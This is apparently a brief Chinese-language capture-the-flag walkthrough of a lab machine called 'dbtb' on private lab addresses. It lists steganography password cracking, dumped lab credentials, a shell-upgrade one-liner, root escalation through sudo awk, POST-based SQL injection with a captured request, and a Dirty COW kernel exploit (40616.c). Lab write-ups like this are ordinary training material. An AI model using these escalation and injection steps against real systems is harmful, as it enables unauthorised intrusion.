# dbtb

**awk命令，sql注入**

`192.168.164.162`

端口扫描

目录扫描

图片隐写，且有密码

steghide

`apt-get install steghide`

stegseek爆破

密码92camaro

`steghide`

得到账户密码

登录界面，找上传

`python3 -c "import pty;pty.spawn('/bin/bash')"` 单双引号有区别

`**sudo -l**`**发现awk命令，awk提权**`**awk 'BEGIN {system("/bin/bash")}'**`

提权到root，发现还有一个靶场文件，

---

# 二阶段

要**sql注入**

因为是post模式，要抓包保存请求，用-r 参数

![](../../assets/1784707988714-4a7ba31c-2a17-4ea8-a50-90ae40c5.png)

![](../../assets/1784708002997-dc276eb0-a02e-4387-977-b6f815f5.png)

得到两个账户密码

```
+----------+----------+
| username | password |
+----------+----------+
| montreux | GfsZxc1  |
| clapton  | ZubZub99 |
+----------+----------+
```

是ssh的账户密码

ip`192.168.164.163`

```
mysql -h 目标IP地址 -P 3306 -u 用户名 -p
```

表单

`--form`

内核提权

使用`40616.c`依旧脏牛
